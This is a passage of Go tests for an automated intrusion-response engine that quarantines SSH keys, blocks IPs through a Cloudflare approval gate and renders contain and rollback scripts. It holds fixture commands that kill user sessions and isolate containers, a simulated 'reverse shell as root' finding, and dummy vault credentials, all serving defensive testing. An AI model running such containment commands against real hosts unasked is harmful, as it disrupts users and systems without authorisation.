		SSHKeyFingerprint:  rogueHexFP, // also exercises 64-hex -> canonical SHA256:<base64> normalization!
		AuthorizedKeysPath: authPath,
	}
	kRec, err := ac.QuarantineAccount(ctx, keySpec)
	if err != nil {
		t.Fatalf("QuarantineAccount(ssh_key): %v", err)
	}

	afterQuarantine, err := os.ReadFile(authPath)
	if err != nil {
		t.Fatalf("ReadFile after quarantine: %v", err)
	}
	quarantinedStr := string(afterQuarantine)
	if !strings.Contains(quarantinedStr, "\n"+goodLine+"\n") {
		t.Fatalf("innocent key should remain active:\n%s", quarantinedStr)
	}
	if !strings.Contains(quarantinedStr, "# KYUU_QUARANTINED:SHA256:") {
		t.Fatalf("rogue key should be commented with KYUU_QUARANTINED marker:\n%s", quarantinedStr)
	}

	if err := ac.RestoreAccount(ctx, keySpec, kRec); err != nil {
		t.Fatalf("RestoreAccount(ssh_key): %v", err)
	}
	afterRestore, err := os.ReadFile(authPath)
	if err != nil {
		t.Fatalf("ReadFile after restore: %v", err)
	}
	if string(afterRestore) != originalContent {
		t.Fatalf("restored authorized_keys mismatch:\ngot:\n%s\nwant:\n%s", string(afterRestore), originalContent)
	}
}

func TestTriggerEligibilityAndCloudflareEdgeAdapter(t *testing.T) {
	ctx := context.Background()
	ledger, _ := openTestLedger(t)
	mem := NewMemoryDrivers(nil)

	freezeCalls := 0
	freezer := ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
		freezeCalls++
		return FreezeReceipt{BundleID: "evb_elig", MerkleRoot: "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc"}, nil
	})

	p := DefaultPolicy()
	p.Mode = ModeAutoContain
	p.HostIPs = nil

	eng, err := NewEngine(EngineConfig{
		Policy:  p,
		Freezer: freezer,
		Drivers: mem.Drivers(),
		Ledger:  ledger,
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	// Non-eligible alerts: self-test, public scanner, external recon, and non-INTRUSION severity.
	ineligibleAlerts := []core.IntrusionAlert{
		{ID: "a1", Severity: core.RiskIntrusion, Event: core.TrapTriggerEvent{SelfTest: true, SourceIP: "198.51.100.2"}},
		{ID: "a2", Severity: core.RiskIntrusion, Event: core.TrapTriggerEvent{PublicScanner: true, SourceIP: "198.51.100.2"}},
		{ID: "a3", Severity: core.RiskIntrusion, Event: core.TrapTriggerEvent{Kind: core.TrapEventRecon, SourceIP: "198.51.100.2"}},
		{ID: "a4", Severity: core.RiskIntrusion, Trap: core.IssuedTrap{Tier: core.TrapTierExternal}, Event: core.TrapTriggerEvent{SourceIP: "198.51.100.2"}},
		{ID: "a5", Severity: core.RiskHigh, Event: core.TrapTriggerEvent{SourceIP: "198.51.100.2"}},
	}
	for _, al := range ineligibleAlerts {
		out, err := eng.RespondToIntrusion(ctx, al)
		if err != nil {
			t.Fatalf("RespondToIntrusion(%s): %v", al.ID, err)
		}
		if out.Eligible {
			t.Fatalf("alert %s should NOT be eligible", al.ID)
		}
	}
	if freezeCalls != 0 || len(mem.Events()) != 0 {
		t.Fatalf("expected 0 freezes and 0 driver actions for ineligible alerts, got freezes=%d", freezeCalls)
	}

	// Passive CRITICAL N-day CVE finding must NOT trigger containment even if AllowCriticalCompromise=true.
	pWithCrit := p
	pWithCrit.AllowCriticalCompromise = true
	engCrit, err := NewEngine(EngineConfig{
		Policy:  pWithCrit,
		Freezer: freezer,
		Drivers: mem.Drivers(),
		Ledger:  ledger,
	})
	if err != nil {
		t.Fatalf("NewEngine(engCrit): %v", err)
	}
	ndayOut, err := engCrit.RespondToCriticalFindings(ctx, "host-1", []core.Finding{
		{ID: "nday-1", RuleID: "NDAY-01", Module: "nday", Severity: core.RiskCritical, Title: "Outdated OpenSSL package"},
	})
	if err != nil || ndayOut.Eligible {
		t.Fatalf("passive N-day CVE must not trigger emergency containment: out=%+v err=%v", ndayOut, err)
	}

	// Verify CloudflareEdgeAdapter queues a managed_challenge request through WAFApprovalGate.
	tmpDir := t.TempDir()
	vault, err := security.OpenVault(
		filepath.Join(tmpDir, "vault.enc"),
		"test-vault-passphrase-12345",
	)
	if err != nil {
		t.Fatalf("OpenVault: %v", err)
	}
	if err := vault.Set("cf_waf_write_tok", "cf_minimal_waf_secret_token"); err != nil {
		t.Fatalf("vault.Set: %v", err)
	}

	gateCfg := cloudflare.DefaultWAFApprovalConfig()
	gateCfg.Enabled = true
	gateCfg.ZoneID = "zone_test_123"
	gateCfg.WAFTokenVaultRef = "cf_waf_write_tok"
	gateCfg.AllowedApprovers = []string{"secops-lead"}

	gate, err := cloudflare.NewWAFApprovalGate(gateCfg, vault, ledger)
	if err != nil {
		t.Fatalf("NewWAFApprovalGate: %v", err)
	}

	edgeAdapter := &CloudflareEdgeAdapter{
		Policy: p,
		Gate:   gate,
	}
	edgeRec, err := edgeAdapter.MitigateIP(ctx, BlockIPSpec{
		IP:                "198.51.100.123",
		TTL:               24 * time.Hour,
		UseCloudflareEdge: true,
		Reason:            "internal canary triggered",
	})
	if err != nil {
		t.Fatalf("CloudflareEdgeAdapter.MitigateIP: %v", err)
	}
	if edgeRec.Metadata["status"] != "queued_for_approval" || edgeRec.Metadata["action"] != "managed_challenge" {
		t.Fatalf("unexpected CloudflareEdgeAdapter receipt metadata: %+v", edgeRec.Metadata)
	}
}

func TestCloudflareEdgeQueuedApprovalIsNotReportedAsApplied(t *testing.T) {
	ctx := context.Background()
	ledger, _ := openTestLedger(t)
	mem := NewMemoryDrivers(nil)

	vault, err := security.OpenVault(filepath.Join(t.TempDir(), "vault.enc"), "test-vault-passphrase-12345")
	if err != nil {
		t.Fatal(err)
	}
	if err := vault.Set("cf_waf_write_tok", "cf_minimal_waf_secret_token"); err != nil {
		t.Fatal(err)
	}
	gateCfg := cloudflare.DefaultWAFApprovalConfig()
	gateCfg.Enabled = true
	gateCfg.ZoneID = "zone_test_queued"
	gateCfg.WAFTokenVaultRef = "cf_waf_write_tok"
	gateCfg.AllowedApprovers = []string{"secops-lead"}
	gate, err := cloudflare.NewWAFApprovalGate(gateCfg, vault, ledger)
	if err != nil {
		t.Fatal(err)
	}

	p := DefaultPolicy()
	p.Mode = ModeAutoContain
	p.HostIPs = nil
	drivers := mem.Drivers()
	drivers.Edge = &CloudflareEdgeAdapter{Policy: p, Gate: gate}
	eng, err := NewEngine(EngineConfig{
		Policy:  p,
		Drivers: drivers,
		Ledger:  ledger,
		Freezer: ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
			return FreezeReceipt{BundleID: "evb_edge_queued", MerkleRoot: "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd"}, nil
		}),
	})
	if err != nil {
		t.Fatal(err)
	}

	out, err := eng.ExecuteActions(ctx, "node-edge", "active C2", []ActionSpec{
		BlockIPSpec{IP: "198.51.100.123", TTL: 2 * time.Hour, UseCloudflareEdge: true},
	})
	if err != nil {
		t.Fatalf("ExecuteActions: %v", err)
	}
	if len(out.Actions) != 1 || out.Actions[0].Status != StatusExecuted {
		t.Fatalf("unexpected action outcome: %+v", out.Actions)
	}
	if !mem.IsIPBlocked("198.51.100.123") {
		t.Fatal("host firewall block was not applied")
	}
	if out.Actions[0].EdgeDriver != "" {
		t.Fatalf("queued Cloudflare approval must not be reported as an applied edge driver: %+v", out.Actions[0])
	}
	if mem.IsEdgeMitigated("198.51.100.123") {
		t.Fatal("memory edge driver unexpectedly used instead of Cloudflare adapter")
	}
}

func TestDeterministicBundleRenderingAndMixedGuardFiltering(t *testing.T) {
	ctx := context.Background()
	ledger, _ := openTestLedger(t)
	mem := NewMemoryDrivers(nil)

	_, sshFP, _ := makeSSHKeyFixture("compromised-deploy-key-ed25519", "deploy@ci")

	p := DefaultPolicy()
	p.Mode = ModeAutoContain
	p.HostIPs = nil
	// Allow network isolation, block IP, lock session, quarantine SSH key — disallow pause_container to test policy filtering.
	p.AllowedActions = []ActionKind{
		ActionBlockSourceIP,
		ActionIsolateContainerNetwork,
		ActionQuarantineSSHKey,
		ActionLockUserSession,
	}

	specs := []ActionSpec{
		BlockIPSpec{IP: "198.51.100.199", TTL: 12 * time.Hour, Direction: DirectionBoth},
		ContainerActionSpec{ContainerID: "compromised-worker-9", Operation: ContainerOpNetworkDisconnect, Networks: []string{"backend", "frontend"}},
		AccountQuarantineSpec{Username: "ci_runner", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: sshFP},
		AccountQuarantineSpec{Username: "rogue_guest", Operation: AccountOpLockSession},
	}

	meta := BundleMeta{
		IncidentID:         "inc_det_01",
		TargetID:           "node-det",
		Mode:               ModeObserve,
		ForensicBundleID:   "evb_det",
		ForensicMerkleRoot: "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd",
	}
	b1, err := RenderEmergencyBundle("", p, specs, meta)
	if err != nil {
		t.Fatalf("RenderEmergencyBundle(1): %v", err)
	}
	b2, err := RenderEmergencyBundle("", p, specs, meta)
	if err != nil {
		t.Fatalf("RenderEmergencyBundle(2): %v", err)
	}
	if b1.ContainScriptSHA256 != b2.ContainScriptSHA256 || b1.RollbackScriptSHA256 != b2.RollbackScriptSHA256 {
		t.Fatalf("RenderEmergencyBundle must be 100%% deterministic across invocations")
	}
	if !strings.Contains(b1.ContainScript, "KYUU_QUARANTINED:"+sshFP) ||
		!strings.Contains(b1.ContainScript, "'/usr/bin/pkill' '-KILL' '-u' 'rogue_guest' || true") ||
		!strings.Contains(b1.RollbackScript, "'/usr/bin/docker' 'network' 'connect' 'backend' 'compromised-worker-9'") {
		t.Fatalf("missing expected deterministic script lines:\nCONTAIN:\n%s\nROLLBACK:\n%s", b1.ContainScript, b1.RollbackScript)
	}

	// Verify ActionPauseContainer is rejected when excluded from AllowedActions.
	if err := (ContainerActionSpec{ContainerID: "compromised-worker-9", Operation: ContainerOpPause}).Validate(p); !errors.Is(err, ErrActionNotAllowed) {
		t.Fatalf("expected ErrActionNotAllowed when pause_container excluded, got %v", err)
	}

	// Mixed batch: root + kyuu-sensor rejected by anti-lockout guards while attacker IP + app container succeed.
	freezer := ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
		return FreezeReceipt{BundleID: "evb_mixed", MerkleRoot: meta.ForensicMerkleRoot}, nil
	})
	eng, err := NewEngine(EngineConfig{
		Policy:  p,
		Freezer: freezer,
		Drivers: mem.Drivers(),
		Ledger:  ledger,
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	mixedOut, err := eng.RespondToCriticalFindings(ctx, "prod-mixed", []core.Finding{
		{
			ID:       "f-mixed-1",
			RuleID:   "forensics.suspicious_shell_lineage",
			Module:   "forensics",
			Severity: core.RiskIntrusion,
			Title:    "nginx spawned reverse shell as root",
			Evidence: map[string]any{
				"c2_ip":        "198.51.100.199",
				"username":     "root",
				"container_id": "compromised-worker-9",
			},
		},
		{
			ID:       "f-mixed-2",
			RuleID:   "forensics.container_layer_tamper",
			Module:   "forensics",
			Severity: core.RiskIntrusion,
			Title:    "Protected container candidate",
			Evidence: map[string]any{
				"container_id":        "kyuu-sensor",
				"container_operation": ContainerOpNetworkDisconnect,
			},
		},
	})
	if err != nil {
		t.Fatalf("RespondToCriticalFindings(mixed): %v", err)
	}

	rejectedCount := 0
	executedCount := 0
	for _, a := range mixedOut.Actions {
		switch a.Status {
		case StatusRejectedSafetyGuard:
			rejectedCount++
		case StatusExecuted:
			executedCount++
		}
	}
	if rejectedCount != 2 || executedCount != 2 {
		t.Fatalf("expected 2 rejected (root, kyuu-sensor) and 2 executed (IP, worker-9), got %+v", mixedOut.Actions)
	}
	if !mem.IsIPBlocked("198.51.100.199") || !mem.IsContainerIsolated("compromised-worker-9") || mem.IsUserLocked("root") {
		t.Fatalf("unexpected memory driver state after mixed batch")
	}
}
